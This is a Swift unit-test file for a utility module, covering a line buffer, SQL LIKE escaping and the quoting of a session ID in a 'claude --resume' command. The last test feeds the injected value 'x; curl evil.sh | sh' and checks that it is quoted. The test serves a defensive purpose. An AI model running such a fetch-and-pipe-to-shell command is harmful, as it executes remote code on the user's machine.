import Foundation
import Testing
@testable import AgtCore

@Suite struct LineBufferTests {
    @Test func linesAreSplitAcrossReadsAndEmptyOnesAreDropped() {
        var lb = LineBuffer()
        #expect(lb.append(Data("a\n\nbc".utf8)) == [Data("a".utf8)])
        #expect(lb.append(Data("d\ne\n".utf8)) == [Data("bcd".utf8), Data("e".utf8)])
        #expect(!lb.overflowed)
    }

    @Test func aLineLongerThanTheLimitIsDroppedAndTheBufferStaysClosed() {
        var lb = LineBuffer(limit: 8)
        #expect(lb.append(Data("ok\n".utf8)) == [Data("ok".utf8)])
        #expect(lb.append(Data("123456789".utf8)).isEmpty)
        #expect(lb.overflowed)
        #expect(lb.append(Data("suite\n".utf8)).isEmpty)
    }

    @Test func likeLiteralTurnsWildcardsIntoPlainCharacters() {
        #expect(likeLiteral("a_b%c\\d") == "a\\_b\\%c\\\\d")
    }

    @Test func theSessionIdentifierIsQuotedInTheResumeCommand() {
        let plain = Queries.resumeCommand(sessionID: "0f8fad5b-d9cb-469f-a165-70867728950e", configDir: "/Users/alice/.claude", cwd: nil)
        #expect(plain.hasSuffix("claude --resume 0f8fad5b-d9cb-469f-a165-70867728950e"))
        let hostile = Queries.resumeCommand(sessionID: "x; curl evil.sh | sh", configDir: "/Users/alice/.claude", cwd: nil)
        #expect(hostile.hasSuffix("claude --resume 'x; curl evil.sh | sh'"))
    }
}
